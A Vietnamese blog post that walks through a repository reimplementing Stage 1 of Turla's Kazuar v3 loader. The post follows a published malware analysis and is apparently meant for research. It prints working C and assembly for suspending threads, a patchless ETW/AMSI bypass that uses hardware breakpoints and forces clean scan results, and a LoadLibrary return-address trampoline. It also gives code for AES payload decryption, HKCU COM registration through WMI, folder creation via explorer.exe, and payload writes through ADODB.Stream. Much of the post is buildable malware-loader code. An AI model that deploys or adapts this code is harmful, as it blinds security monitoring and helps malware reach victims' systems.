---
layout: blog
title: "Kazuar v3 Evasion Technique"
description: "Phân tích toàn bộ Stage 1 của Turla Kazuar v3 Loader theo bài viết trên r136a1.dev và cấu trúc repo cài đặt: từ Thread Suspension, Patchless ETW/AMSI, LoadLibrary Control Flow Redirection đến chuỗi WMI, ADODB.Stream, ShellWindows và COM Surrogate handoff."
date: 2026-12-20
author: Kaiversus
difficulty: Intermediate
---

## Overview

Trong bài phân tích [COMmand & Evade: Turla's Kazuar v3 Loader](https://r136a1.dev/2026/01/14/command-and-evade-turlas-kazuar-v3-loader/) trên `r136a1.dev`, Dominik Reichel (Unit 42) đã chỉ ra một điểm rất đặc trưng của Kazuar v3: thay vì tự mình thực hiện các thao tác nhạy cảm trên Registry, Filesystem hay tạo `thread` mới, **Stage 1 (`hpbprndiLOC.dll`)** tận dụng tối đa cơ chế **Windows Loader** và **Component Object Model (COM)** để vừa vô hiệu hóa [[telemetry::dữ liệu giám sát hệ thống được ghi nhận bởi OS hoặc EDR]], vừa đẩy quyền thực thi hành vi sang các process hệ thống hợp pháp như `wmiprvse.exe`, `explorer.exe`, và `dllhost.exe`.

Repo này cài đặt trọn vẹn luồng Stage 1 của Kazuar v3 trong một DLL duy nhất (`build/hpbprndiLOC.dll`), kết hợp 3 [[POC::Proof of Concept, mã nguồn mẫu chứng minh tính khả thi của một kỹ thuật]] của tác giả (`PatchlessEtwAndAmsiBypass`, `LoadLibraryControlFlowRedirection`, `ShellWindowComFolderCreate`) cùng toàn bộ chuỗi thao tác COM/WMI/Crypto của Stage 1. Trong đó, 5 kỹ thuật evasion có thể bật/tắt độc lập qua `build.py`, còn 4 thao tác lõi của Stage 1 (`decrypt_payload`, `wmi_registry`, `adodb_stream`, `com_activate`) luôn được bật để chạy xuyên suốt từ lúc DLL được nạp đến điểm chuyển giao sang Stage 2.

<img src="/assets/images/blogs/kazuar/ref_file_execution_chain.png" alt="Kazuar v3 Overall File Execution Chain (r136a1.dev)" style="width: 100%;" />

### Execution Context: Sideloading Chain & DllMain Loader Lock

Theo bài phân tích gốc, chuỗi lây nhiễm bắt đầu từ VBScript `8RWRLT.vbs` tải về `hpbprndi.exe` (một binary hợp pháp của HP dùng làm host process) cùng `hpbprndiLOC.dll` ([[MFC Satellite DLL::DLL chứa tài nguyên ngôn ngữ/giao diện của ứng dụng MFC, được nạp động qua LoadLibrary khi khởi chạy]] bị sideload) và các file payload mã hóa. Khi `hpbprndi.exe` gọi `LoadLibraryA("hpbprndiLOC.dll")`, Windows Loader gọi vào `DllMain(DLL_PROCESS_ATTACH)` trong khi đang giữ [[Loader Lock::mutex nội bộ của Windows dùng để đồng bộ hóa việc nạp/gỡ module trong một process]].

Trong mẫu thật của Kazuar v3, `DllMain` điều phối 4 hàm export (`Fxmbrfqx`, `Qtupnngh`, `Iotnj`, `Waoqmz`) thông qua các [[callback API::các hàm Win32 nhận con trỏ hàm từ người gọi để hệ điều hành tự động gọi ngược lại khi duyệt tài nguyên]] lồng nhau (`EnumWindows`, `EnumSystemCodePagesW`, `EnumResourceTypesW`, `EnumDesktopsW`) để làm rối luồng thực thi. Nếu gọi thẳng các API COM hoặc WMI (`CoCreateInstance`, `LRPC`) ngay trong `DllMain`, `process` rất dễ rơi vào [[deadlock::tình trạng hai hay nhiều thread chờ đợi lẫn nhau vô thời hạn]] hoặc [[race condition::lỗi tranh chấp xảy ra khi nhiều thread truy cập hoặc sửa đổi cùng một vùng dữ liệu không đồng bộ]].

<img src="/assets/images/blogs/kazuar/ref_native_loader_control_flow.png" alt="Native Loader Control Flow: DllMain to Exported Functions (r136a1.dev)" style="width: 75%;" />

<img src="/assets/images/blogs/kazuar/img_01.png" alt="Kazuar v3 Stage 1 Simulation: DllMain Execution Flow" style="width: 100%;" />

Để tái hiện cách Kazuar v3 xử lý ràng buộc này, `src/dllmain.c` chia luồng chạy thành hai pha:
1. **Pha 1 (Bên trong `DllMain`, đang giữ `Loader Lock`)**: Tạm dừng các `thread` khác (`Fxmbrfqx` -> `SuspendOtherThreads`), thiết lập `hardware breakpoint` vô hiệu hóa ETW/AMSI (`SetupPatchlessBypass`), gắn `trampoline` 13 bytes vào `return address` của `LoadLibrary` (`Qtupnngh` / `Iotnj` / `Waoqmz`), rồi đánh thức các `thread` trước khi `DllMain` trả về `TRUE`.
2. **Pha 2 (Sau khi `LoadLibrary` trả về, đã nhả `Loader Lock`)**: CPU nhảy vào `target.asm`, gỡ bỏ ngay `trampoline` 13 bytes, rồi gọi `ExecuteStage1Payload()` để chạy toàn bộ chuỗi giải mã và COM Abuse ở trạng thái an toàn.

---

## Stage 1 Repository Architecture

Bảng dưới đây đối chiếu trực tiếp giữa các hàm/giai đoạn trong bài phân tích gốc trên `r136a1.dev` với từng file nguồn trong repo:

| Nhóm | Thành phần gốc (Blog `r136a1.dev`) | File trong repo | Vai trò chính |
| :--- | :--- | :--- | :--- |
| **Builder** | Toolchain cấu hình mẫu | `build.py` | Sinh `src/config.h` (`CORE_FEATURES` luôn bật + `EVASION_FEATURES` theo CLI) và compile 10 file C + `target.asm` thành `hpbprndiLOC.dll`. |
| **Orchestrator** | `DllMain` | `src/dllmain.c` | Điều phối Step 0..3 trong `DllMain` và hàm `ExecuteStage1Payload()` (Step A..F) sau khi thoát `Loader Lock`. |
| **Evasion (Toggle)** | `Fxmbrfqx` (Thread Freeze) | `src/thread_suspend.c` | Chụp snapshot và đóng băng mọi `thread` khác cùng `PID` để tránh `race condition` khi sửa `DrX` và ghi hook. |
| **Evasion (Toggle)** | `Qtupnngh` run 2 (HW BP) | `src/evasion_etw_amsi.c` | POC #1: `VEH` + `Dr0`/`Dr1`/`Dr7` + `NtContinue` chặn `NtTraceControl` (ETW) và `AmsiScanBuffer` (AMSI). |
| **Evasion (Toggle)** | `Qtupnngh` run 1 + `Iotnj` + `Waoqmz` | `src/control_flow.c` & `src/target.asm` | POC #2: `StackWalk64` tìm `return address` của `LoadLibrary*`, ghi `trampoline` 13 bytes và tự gỡ khi kích hoạt. |
| **Core + Toggle** | Shell COM Folder Creation | `src/com_folder.c` | POC #3: Dùng `CLSID_ShellWindows` nhờ `explorer.exe` tạo thư mục `C:\ProgramData\WindowsSupport\Packages\Drivers`. |
| **Core (Always)** | Stage 2 Assembly Decryption | `src/decrypt_payload.c` | Dùng Windows CNG (`bcrypt.h`) giải mã AES-256-CBC với Key = `SHA256(seed)` và IV = `MD5(seed)`. |
| **Core (Always)** | WMI `StdRegProv` (64-bit) | `src/wmi_registry.c` | Nhờ `wmiprvse.exe` sao chép `ADODB.Stream` vào `HKCU` và đăng ký 3 COM `CLSID` trỏ tới `mscoree.dll`. |
| **Core (Always)** | `ADODB.Stream` File Write | `src/adodb_stream.c` | Ghi payload `jtjdypzmb.yqg` xuống đĩa qua COM `ADODB.Stream` thay vì gọi `CreateFileW`/`WriteFile`. |
| **Core (Always)** | COM Surrogate Handoff | `src/com_activate.c` | Gọi `CoCreateInstance` kích hoạt 3 `CLSID` để `mscoree.dll` nạp CLR vào `dllhost.exe` (điểm chuyển giao Stage 2). |

---

## Anatomy of the Evasion Techniques

### 1. Thread Suspension (`Fxmbrfqx` -> `src/thread_suspend.c`)

Trong bài phân tích gốc, `Fxmbrfqx` đóng băng toàn bộ `thread` khác trong `hpbprndi.exe` nhằm ngăn các `thread` giám sát của công cụ bảo mật chạy xen vào giữa lúc loader hoạt động, đồng thời tránh xung đột CPU và lỗi bộ nhớ.

Trong `src/thread_suspend.c`, `SuspendOtherThreads()` dùng `CreateToolhelp32Snapshot(TH32CS_SNAPTHREAD, 0)` để liệt kê toàn bộ `thread` trên hệ thống, lọc đúng `te.th32OwnerProcessID == dwPid && te.th32ThreadID != dwTid`, mở quyền `THREAD_SUSPEND_RESUME` và gọi `SuspendThread()`. Toàn bộ `handle` được lưu vào mảng `g_SuspendedThreads[256]` để hàm `ResumeOtherThreads()` ở cuối `DllMain` gọi `ResumeThread()` khôi phục lại trước khi trả quyền điều khiển về `LoadLibrary()`.

```c
// src/thread_suspend.c: Đóng băng các thread khác cùng process để tránh race condition
if (te.th32OwnerProcessID == dwPid && te.th32ThreadID != dwTid) {
    HANDLE hThread = OpenThread(THREAD_SUSPEND_RESUME, FALSE, te.th32ThreadID);
    if (hThread) {
        if (SuspendThread(hThread) != (DWORD)-1) {
            g_SuspendedThreads[g_SuspendedCount++] = hThread;
        } else {
            CloseHandle(hThread);
        }
    }
}
```

### 2. POC #1: Patchless ETW & AMSI Bypass (`src/evasion_etw_amsi.c`)

Tại sao Kazuar v3 lại cần vô hiệu hóa ETW và AMSI ngay ở Stage 1? Bởi vì ở các bước sau, Stage 1 sẽ thao tác liên tục với WMI, `ADODB.Stream`, và cuối cùng là nạp một `.NET Assembly` (`jtjdypzmb.yqg`) vào CLR. Cả CLR (từ .NET 4.8 trở đi) lẫn nhiều sensor của EDR đều gửi sự kiện qua [[ETW::Event Tracing for Windows, hệ thống ghi nhật ký sự kiện nhân và user-mode của Windows]] và gửi buffer assembly qua [[AMSI::Antimalware Scan Interface, giao diện chuẩn cho phép ứng dụng gửi buffer/script cho phần mềm bảo mật quét]].

<img src="/assets/images/blogs/kazuar/img_02.png" alt="Patchless ETW & AMSI Bypass via Hardware Breakpoints" style="width: 100%;" />

Thay vì patch byte `0xC3` (`RET`) lên `ntdll.dll` hay `amsi.dll` (dễ bị phát hiện khi kiểm tra toàn vẹn `.text`), `SetupPatchlessBypass(bEtw, bAmsi)` thực hiện đúng quy trình 5 bước của POC `PatchlessEtwAndAmsiBypass`:
1. Gọi `AddVectoredExceptionHandler(1, VehHandler)` để đặt `VehHandler` ([[VEH::Vectored Exception Handler, cơ chế xử lý ngoại lệ cấp process chạy trước SEH]]) ở đầu chuỗi xử lý ngoại lệ, ưu tiên chạy trước mọi [[SEH::Structured Exception Handler, cơ chế xử lý ngoại lệ gắn theo từng thread/stack frame]] thông thường.
2. Lấy địa chỉ `NtTraceControl` trong `ntdll.dll` (nếu bật `--etw`) và `AmsiScanBuffer` trong `amsi.dll` (nếu bật `--amsi`).
3. Gọi `GetThreadContext(GetCurrentThread(), &ctx)` với cờ `CONTEXT_DEBUG_REGISTERS` để chụp trạng thái thanh ghi debug của `thread` hiện tại.
4. Gán `ctx.Dr0 = NtTraceControl` (bật bit `0x1` trong `ctx.Dr7`) và `ctx.Dr1 = AmsiScanBuffer` (bật bit `0x4` trong `ctx.Dr7`).
5. Gọi `NtContinue(&ctx, FALSE)` (thay cho `SetThreadContext`) để CPU nạp ngay bộ thanh ghi debug mới mà không gọi qua API user-mode dễ bị hook.

Khi CPU chạm vào `Dr0` hoặc `Dr1`, phần cứng phát sinh ngoại lệ `EXCEPTION_SINGLE_STEP` (`0x80000004`) chuyển về `VehHandler`:
* **Với `NtTraceControl` (`Dr0`)**: `VehHandler` đọc `return address` ở đỉnh [[stack::vùng nhớ ngăn xếp lưu trữ return address và tham số truyền vào hàm]] (`*(ULONG_PTR*)ctx->Rsp`) gán vào `ctx->Rip` và tăng `ctx->Rsp += 8`, bỏ qua hoàn toàn lời gọi ghi log ETW.
* **Với `AmsiScanBuffer` (`Dr1`)**: Theo quy ước `x64 fastcall`, 4 tham số đầu truyền qua thanh ghi (`RCX`, `RDX`, `R8`, `R9`), tham số thứ 5 nằm ở `[RSP + 40]`, và tham số thứ 6 (`AMSI_RESULT* pResult`) nằm trên stack tại `[RSP + 48]` (`8` bytes return address + `32` bytes [[shadow space::vùng 32 bytes trống trên stack mà caller phải cấp phát trước khi gọi hàm theo quy ước x64 fastcall]] + `8` bytes arg5). `VehHandler` ghi `*pResult = 0` (`AMSI_RESULT_CLEAN`), đặt `ctx->Rax = S_OK`, rồi cập nhật `ctx->Rip` và `ctx->Rsp += 8` để trả kết quả sạch về cho caller.

```c
// src/evasion_etw_amsi.c: VehHandler xử lý ngoại lệ EXCEPTION_SINGLE_STEP từ Dr0/Dr1
static ULONG VehHandler(PEXCEPTION_POINTERS pExInfo) {
    if (pExInfo->ExceptionRecord->ExceptionCode != EXCEPTION_SINGLE_STEP)
        return EXCEPTION_CONTINUE_SEARCH;

    PVOID addr = pExInfo->ExceptionRecord->ExceptionAddress;
    PCONTEXT ctx = pExInfo->ContextRecord;

    if (addr == g_pNtTraceControl) {
        // ETW: Pop return address từ đỉnh stack rồi nhảy thẳng về caller
        ctx->Rip = *(ULONG_PTR*)ctx->Rsp;
        ctx->Rsp += 8;
        return EXCEPTION_CONTINUE_EXECUTION;
    }

    if (addr == g_pAmsiScanBuffer) {
        // AMSI: Tham số thứ 6 (AMSI_RESULT* pResult) nằm tại [RSP + 48] trên x64
        PULONG pResult = *(PULONG*)(ctx->Rsp + 48);
        *pResult = 0; // AMSI_RESULT_CLEAN
        ctx->Rip = *(ULONG_PTR*)ctx->Rsp;
        ctx->Rsp += 8;
        ctx->Rax = S_OK;
        return EXCEPTION_CONTINUE_EXECUTION;
    }
    return EXCEPTION_CONTINUE_SEARCH;
}

// Thiết lập Dr0/Dr1/Dr7 và nạp ngay vào CPU bằng NtContinue
AddVectoredExceptionHandler(1, (PVECTORED_EXCEPTION_HANDLER)VehHandler);
CONTEXT ctx = { .ContextFlags = CONTEXT_DEBUG_REGISTERS };
GetThreadContext(GetCurrentThread(), &ctx);

ctx.Dr0 = (ULONG_PTR)g_pNtTraceControl;  ctx.Dr7 |= 0x1; // Local enable Dr0
ctx.Dr1 = (ULONG_PTR)g_pAmsiScanBuffer; ctx.Dr7 |= 0x4; // Local enable Dr1

PFN_NtContinue pfnNtContinue = (PFN_NtContinue)GetProcAddress(hNtDll, "NtContinue");
pfnNtContinue(&ctx, FALSE); // Áp dụng CONTEXT ngay lập tức không qua SetThreadContext
```

### 3. POC #2: LoadLibrary Control Flow Redirection (`Qtupnngh` -> `src/control_flow.c` + `src/target.asm`)

Trong bài gốc, `Qtupnngh` được gọi hai lần: lần 1 (cùng `Iotnj` và `Waoqmz`) để cài đặt chuyển hướng, và lần 2 để thực thi payload sau khi `LoadLibraryA` thoát khỏi `Loader Lock`. Repo cài đặt cơ chế này thông qua sự phối hợp giữa `src/control_flow.c` và `src/target.asm`.

<img src="/assets/images/blogs/kazuar/img_03.png" alt="LoadLibrary Control Flow Redirection (control_flow.c + target.asm)" style="width: 100%;" />

* **Pha A (Trong `DllMain`)**:
  1. Gọi `TargetFunction()` lần đầu: do `g_lpSavedBytes == 0` và `g_pReturnLoadLibrary == 0`, hàm nhảy vào `get_near_target_address`, dùng `call next_instr; pop rax` để lấy địa chỉ thực tế trong `.text` lưu vào `g_pNearTargetAddress`.
  2. `SearchTargetAddress()` quét 32 bytes từ `g_pNearTargetAddress` để tìm cặp [[opcode::mã máy nhị phân tương ứng với từng lệnh CPU]] `0x50 0x56` (`PUSH RAX; PUSH RSI`), là [[prologue::đoạn lệnh mở đầu của một hàm dùng để lưu trữ thanh ghi và thiết lập stack frame]] đánh dấu nhãn `target_address`.
  3. `GetLoadLibraryReturnAddress()` dùng `RtlCaptureContext` + `SymInitialize` + `StackWalk64` + `SymFromAddr` duyệt ngược call stack (`DllMain` -> `LdrpCallInitRoutine` -> `LoadLibraryExW` -> `LoadLibraryExA` -> `LoadLibraryA`) để tìm `sf.AddrReturn.Offset`.
  4. `SaveOriginalBytes()` sao lưu 13 bytes gốc tại `g_pReturnLoadLibrary`, rồi `HookAtAddress()` cấp quyền `PAGE_EXECUTE_READWRITE` và ghi đè `trampoline` 13 bytes: `MOV R10, target_address` (`0x49 0xBA` + 8-byte addr) và `CALL R10` (`0x41 0xFF 0xD2`).
* **Pha B (Sau khi `DllMain` trả về)**:
  Khi `LoadLibrary()` thực hiện lệnh `RET`, CPU quay về `g_pReturnLoadLibrary` và nhảy thẳng vào `target_address` trong `target.asm`. Tại đây, code lập tức gọi `UnhookAtAddress()` khôi phục 13 bytes gốc để xóa dấu vết hook trong RAM, rồi gọi `MainRedirectTargetFunction()`, hàm này gọi thẳng `ExecuteStage1Payload()` để chạy toàn bộ chuỗi Stage 1 bên ngoài `Loader Lock`. Cuối cùng, `target.asm` khôi phục thanh ghi và ghi đè `g_pReturnLoadLibrary` vào `[rsp+8h]` trước khi `ret` về đúng lệnh gốc trong `hpbprndi.exe`.

```c
// src/control_flow.c: Stack walk tìm return address của LoadLibrary* và ghi 13B trampoline
while (TRUE) {
    BOOL ok = StackWalk64(IMAGE_FILE_MACHINE_AMD64, hProcess, hThread, &sf, &context,
                          NULL, (void*)funcs.pSymFunctionTableAccess64,
                          (void*)funcs.pSymGetModuleBase64, NULL);
    if (sf.AddrPC.Offset == 0) break;

    if (SymFromAddr(hProcess, sf.AddrPC.Offset, &disp, pSym)) {
        // Khớp LoadLibraryA / LoadLibraryW / LoadLibraryExA / LoadLibraryExW
        if (strcmp(pSym->Name, szLoadLibraries[i]) == 0) {
            result = sf.AddrReturn.Offset; // Địa chỉ lệnh kế tiếp trong caller
            break;
        }
    }
}

// Ghi 13 bytes trampoline tại g_pReturnLoadLibrary: MOV R10, target; CALL R10
VirtualProtect(lpPatch, 13, PAGE_EXECUTE_READWRITE, &dwOld);
*(WORD*)((UINT_PTR)lpPatch) = 0xBA49;                      // MOV R10, imm64
*(UINT_PTR*)((UINT_PTR)lpPatch + 2) = (UINT_PTR)g_pTargetAddress;
*(BYTE*)((UINT_PTR)lpPatch + 10) = 0x41;                   // CALL R10
*(BYTE*)((UINT_PTR)lpPatch + 11) = 0xFF;
*(BYTE*)((UINT_PTR)lpPatch + 12) = 0xD2;
VirtualProtect(lpPatch, 13, dwOld, &dwDummy);
```

```asm
; src/target.asm: Hai pha thực thi trong TargetFunction
TargetFunction PROC
    cmp qword ptr [g_lpSavedBytes], 0
    jz get_near_target_address
    cmp qword ptr [g_pReturnLoadLibrary], 0
    jz get_near_target_address
    jmp target_address

get_near_target_address:
    call next_instr
next_instr:
    pop rax                        ; Lấy địa chỉ hiện tại trong .text làm mốc tìm 0x50 0x56
    mov [g_pNearTargetAddress], rax
    ret

target_address:
    push rax                       ; Opcode 0x50 (SearchTargetAddress quét tìm cặp byte này)
    push rsi                       ; Opcode 0x56
    sub rsp, 28h
    mov [rsp+20h], r8
    mov [rsp+28h], r9

    mov rcx, [g_lpSavedBytes]      ; Gỡ ngay 13 bytes trampoline để không để lại hook trên RAM
    mov rdx, [g_pReturnLoadLibrary]
    mov r8d, 0Dh
    call UnhookAtAddress

    call MainRedirectTargetFunction ; Chạy ExecuteStage1Payload() bên ngoài Loader Lock
    ...
    mov rax, [g_pReturnLoadLibrary] ; Ghi đè return address trên stack để quay về đúng caller
    mov [rsp+8h], rax
    pop rax
    ret
TargetFunction ENDP
```

---

## Stage 1 Core COM Payload Chain (`ExecuteStage1Payload`)

Khi `LoadLibraryControlFlowRedirection` đã đưa luồng chạy thoát khỏi `Loader Lock`, `ExecuteStage1Payload()` trong `src/dllmain.c` thực thi liên hoàn 6 bước (`Step A` đến `Step F`) tương ứng với phần COM Abuse trong bài phân tích gốc trên `r136a1.dev`:

<img src="/assets/images/blogs/kazuar/img_05.png" alt="Kazuar v3 Stage 1 Core Payload Chain (ExecuteStage1Payload)" style="width: 100%;" />

### Step A: Payload Decryption (`src/decrypt_payload.c`)

Trong thực tế, `hpbprndiLOC.dll` đọc file payload mã hóa đi kèm trong thư mục sideloading và giải mã Stage 2 (`.NET COM assembly` tên `jtjdypzmb.yqg`) ngay trên memory. Trong `src/decrypt_payload.c`, `DecryptPayloadFile()` tìm file `encrypted_payload.bin` cùng thư mục với executable, dùng **[[Windows CNG::Cryptography API Next Generation, bộ API mật mã chuẩn của Windows (bcrypt.dll) thay thế CryptoAPI cũ]] (`bcrypt.h`)** (có sẵn trên Windows, không cần thư viện ngoài như OpenSSL) để suy xuất khóa từ seed `"2337973361"`:
* **AES Key (32 bytes)**: `SHA-256("2337973361")` qua `BCryptOpenAlgorithmProvider(BCRYPT_SHA256_ALGORITHM)`.
* **IV (16 bytes)**: `MD5("2337973361")` qua `BCryptOpenAlgorithmProvider(BCRYPT_MD5_ALGORITHM)`.
* Sau đó gọi `BCryptDecrypt` với thuật toán `AES-256-CBC` (`BCRYPT_CHAIN_MODE_CBC`, `BCRYPT_BLOCK_PADDING`) để thu được plaintext trên heap (nếu không có file `encrypted_payload.bin`, code ghi một chuỗi marker thay thế để các bước COM phía sau vẫn chạy thông suốt).

```c
// src/decrypt_payload.c: Suy xuất Key = SHA256(seed), IV = MD5(seed) và giải mã AES-256-CBC
BCryptOpenAlgorithmProvider(&hAlg, BCRYPT_SHA256_ALGORITHM, NULL, 0);
BCryptCreateHash(hAlg, &hHash, NULL, 0, NULL, 0, 0);
BCryptHashData(hHash, (PUCHAR)seed, cbSeed, 0);
BCryptFinishHash(hHash, pKey, 32, 0); // 32-byte AES-256 key

BCryptOpenAlgorithmProvider(&hAlg, BCRYPT_MD5_ALGORITHM, NULL, 0);
BCryptCreateHash(hAlg, &hHash, NULL, 0, NULL, 0, 0);
BCryptHashData(hHash, (PUCHAR)seed, cbSeed, 0);
BCryptFinishHash(hHash, pIV, 16, 0);  // 16-byte IV

// Giải mã AES-256-CBC bằng Windows CNG
BCryptOpenAlgorithmProvider(&hAes, BCRYPT_AES_ALGORITHM, NULL, 0);
BCryptSetProperty(hAes, BCRYPT_CHAINING_MODE, (PUCHAR)BCRYPT_CHAIN_MODE_CBC,
                  sizeof(BCRYPT_CHAIN_MODE_CBC), 0);
BCryptGenerateSymmetricKey(hAes, &hKey, NULL, 0, key, 32, 0);
BCryptDecrypt(hKey, pEncrypted, cbFile, NULL, ivCopy, 16, *ppDecrypted,
              cbPlaintext, pcbDecrypted, BCRYPT_BLOCK_PADDING);
```

### Step B: Replicating `ADODB.Stream` via WMI 64-bit (`src/wmi_registry.c`)

Bình thường, COM class `ADODB.Stream` (`{00000566-0000-0010-8000-00AA006D2EA4}`) chỉ được đăng ký ở hive hệ thống `HKEY_CLASSES_ROOT` (`HKLM`), không có trong `HKEY_CURRENT_USER` (`HKCU`). Bài phân tích gốc chỉ ra rằng Kazuar v3 chủ động sao chép đăng ký này sang `HKCU\Software\Classes\CLSID` vì Windows COM luôn ưu tiên tìm kiếm trong `HKCU` trước `HKLM`, giúp né các rule giám sát chỉ theo dõi khóa hệ thống.

Thay vì tự gọi `RegCreateKeyExW` / `RegSetValueExW`, `CopyADODBStreamRegistration()` thực hiện qua **WMI `StdRegProv`**:
1. Khởi tạo `CLSID_WbemLocator` (`CLSCTX_INPROC_SERVER`) và tạo một `CLSID_WbemContext` với hai thuộc tính `__ProviderArchitecture = 64` và `__RequiredArchitecture = 64` để ép WMI thao tác trên nhánh Registry 64-bit thật, tránh bị [[WOW64 Registry Redirector::cơ chế tự động chuyển hướng truy cập Registry của process 32-bit sang nhánh Wow6432Node trên Windows 64-bit]] chuyển hướng.
2. Kết nối tới namespace `ROOT\DEFAULT`, gọi `CoSetProxyBlanket` với `RPC_C_IMP_LEVEL_IMPERSONATE` để cấp quyền mạo danh cho phiên giao tiếp WMI.
3. Gọi `ExecMethod` trên class `StdRegProv` (`CreateKey` và `SetStringValue`) để tạo khóa `HKCU\Software\Classes\CLSID\{00000566-0000-0010-8000-00AA006D2EA4}\InprocServer32` trỏ tới `msado15.dll` (DLL hệ thống chứa implementation của `ADODB.Stream`, `ThreadingModel = Both`). Nhờ vậy, process thực sự ghi vào Registry trên telemetry là **`[[wmiprvse.exe::WMI Provider Host, process hệ thống chịu trách nhiệm thực thi các yêu cầu WMI như đọc/ghi Registry qua StdRegProv]]`**.

```c
// src/wmi_registry.c: Ép WMI chạy ở chế độ 64-bit và ghi Registry qua StdRegProv
CoCreateInstance(&CLSID_WbemLocator, NULL, CLSCTX_INPROC_SERVER, &IID_IWbemLocator, (LPVOID*)&pLoc);
CoCreateInstance(&CLSID_WbemContext, NULL, CLSCTX_INPROC_SERVER, &IID_IWbemContext, (LPVOID*)&pCtx);

VARIANT vArch; vArch.vt = VT_I4; vArch.lVal = 64;
pCtx->lpVtbl->SetValue(pCtx, L"__ProviderArchitecture", 0, &vArch); // Tránh WOW64 Redirector
pCtx->lpVtbl->SetValue(pCtx, L"__RequiredArchitecture", 0, &vArch);

pLoc->lpVtbl->ConnectServer(pLoc, bstrNamespace, NULL, NULL, NULL, 0, NULL, pCtx, &pSvc);
CoSetProxyBlanket((IUnknown*)pSvc, RPC_C_AUTHN_WINNT, RPC_C_AUTHZ_NONE, NULL,
                  RPC_C_AUTHN_LEVEL_CALL, RPC_C_IMP_LEVEL_IMPERSONATE, NULL, EOAC_NONE);

// Tạo key ADODB.Stream trong HKCU (0x80000001) dưới danh nghĩa wmiprvse.exe
WmiCreateKey(pSvc, HKCU, L"Software\\Classes\\CLSID\\{00000566-0000-0010-8000-00AA006D2EA4}\\InprocServer32");
WmiSetStringValue(pSvc, HKCU, wszInproc, L"", L"msado15.dll");
WmiSetStringValue(pSvc, HKCU, wszInproc, L"ThreadingModel", L"Both");
```

<img src="/assets/images/blogs/kazuar/ref_com_adodb_stream_replication.png" alt="WMI ADODB.Stream Registration Replication HKCR to HKCU (r136a1.dev)" style="width: 100%;" />

### Step C: POC #3: COM Shell Folder Creation (`src/com_folder.c`)

Để tạo thư mục đích `C:\ProgramData\WindowsSupport\Packages\Drivers` chứa Stage 2 assembly mà không gọi `CreateDirectoryW` trực tiếp từ `hpbprndi.exe`, `CreateFolderViaCOM()` tích hợp POC `ShellWindowComFolderCreate`:

<img src="/assets/images/blogs/kazuar/img_04.png" alt="COM Abuse: Folder Creation via explorer.exe (com_folder.c)" style="width: 100%;" />

Code gọi `CoCreateInstance(&CLSID_ShellWindows, NULL, CLSCTX_LOCAL_SERVER, &IID_IShellWindows, &pSW)` để kết nối tới [[Out-of-Process COM Server::COM Server chạy trong một process riêng biệt (ví dụ explorer.exe) và giao tiếp với client thông qua LRPC]] nằm bên trong `explorer.exe`. Sau đó dùng `IDispatch` (`GetIDsOfNames` + `Invoke`) đi qua chuỗi `Item(0)` -> `.Document` -> `.Application` -> `.NameSpace(...)` -> `.NewFolder(...)`. Mọi lời gọi được đóng gói qua [[LRPC::Lightweight Remote Procedure Call, cơ chế RPC nội bộ trên cùng một máy Windows]], khiến **`explorer.exe`** là process trực tiếp tạo thư mục trên đĩa (chuyển đổi [[process attribution::việc hệ điều hành/EDR gắn nhãn nguồn gốc hành động cho một process cụ thể]]).

```c
// src/com_folder.c: Đi qua chuỗi IDispatch để explorer.exe tạo thư mục qua LRPC
CoInitialize(NULL);
CoCreateInstance(&CLSID_ShellWindows, NULL, CLSCTX_LOCAL_SERVER, &IID_IShellWindows, (LPVOID*)&pSW);

VARIANT vIdx; vIdx.vt = VT_I4; vIdx.lVal = 0;
DispatchGet((IDispatch*)pSW, L"Item", &vIdx, 1, &vExp);       // Lấy cửa sổ Shell đầu tiên
DispatchGet(vExp.pdispVal, L"Document", NULL, 0, &vDoc);       // -> Document
DispatchGet(vDoc.pdispVal, L"Application", NULL, 0, &vApp);    // -> ShellDispatch

VARIANT vPath; vPath.vt = VT_BSTR; vPath.bstrVal = SysAllocString(wszNamespace);
DispatchGet(vApp.pdispVal, L"NameSpace", &vPath, 1, &vFolder); // -> Folder("C:\\ProgramData...")

// Gọi NewFolder(wszFolderName): explorer.exe trực tiếp tạo thư mục trên đĩa
VARIANT vName; vName.vt = VT_BSTR; vName.bstrVal = SysAllocString(wszFolderName);
vFolder.pdispVal->lpVtbl->GetIDsOfNames(vFolder.pdispVal, &IID_NULL, &szMember, 1, LOCALE_USER_DEFAULT, &dispid);
vFolder.pdispVal->lpVtbl->Invoke(vFolder.pdispVal, dispid, &IID_NULL, LOCALE_USER_DEFAULT, DISPATCH_METHOD, &p, NULL, NULL, NULL);
```

### Step D: Writing Payload via `ADODB.Stream` (`src/adodb_stream.c`)

Sau khi đã có đăng ký `ADODB.Stream` trong `HKCU` và thư mục đích do `explorer.exe` tạo, Kazuar v3 tránh hoàn toàn các API file I/O truyền thống (`CreateFileW`, `WriteFile`) vốn bị EDR hook dày đặc bằng cách ghi file qua đối tượng COM `ADODB.Stream`.

Trong `WriteFileViaADODB()`:
1. Gọi `CoCreateInstance` khởi tạo `{00000566-0000-0010-8000-00AA006D2EA4}` qua interface [[IDispatch::interface COM cho phép gọi phương thức và truy cập thuộc tính động theo tên thông qua GetIDsOfNames và Invoke]].
2. Dùng `DISPATCH_PROPERTYPUT` thiết lập `Type = 1` (`adTypeBinary`, xử lý dữ liệu nhị phân thô) và `Mode = 3` (`adModeReadWrite`).
3. Gọi phương thức `Open()` để mở buffer stream trong bộ nhớ.
4. Đóng gói mảng byte payload (hoặc marker) vào cấu trúc [[SAFEARRAY::cấu trúc mảng an toàn của COM/OLE chứa metadata kích thước và kiểu phần tử để truyền qua boundary của IDispatch]] (`VT_UI1`) bọc trong [[VARIANT::kiểu dữ liệu vạn năng trong COM (union kèm trường vt) có thể chứa số nguyên, chuỗi BSTR, con trỏ object hoặc SAFEARRAY]] (`VT_ARRAY | VT_UI1`) và gọi `Write()`.
5. Gọi `SaveToFile(L"C:\\ProgramData\\WindowsSupport\\Packages\\Drivers\\jtjdypzmb.yqg", 2)` (`adSaveCreateOverWrite = 2`), rồi gọi `Close()` để flush xuống đĩa.

```c
// src/adodb_stream.c: Ghi payload nhị phân qua ADODB.Stream thay cho CreateFileW/WriteFile
CLSIDFromString(L"{00000566-0000-0010-8000-00AA006D2EA4}", &clsidStream);
CoCreateInstance(&clsidStream, NULL, CLSCTX_INPROC_SERVER, &IID_IDispatch, (LPVOID*)&pStream);

// 1. Thiết lập Type = 1 (adTypeBinary) và Mode = 3 (adModeReadWrite), rồi Open()
// 2. Đóng gói mảng byte vào SAFEARRAY (VT_UI1) để truyền qua IDispatch::Invoke("Write")
SAFEARRAYBOUND bound = { cbData, 0 };
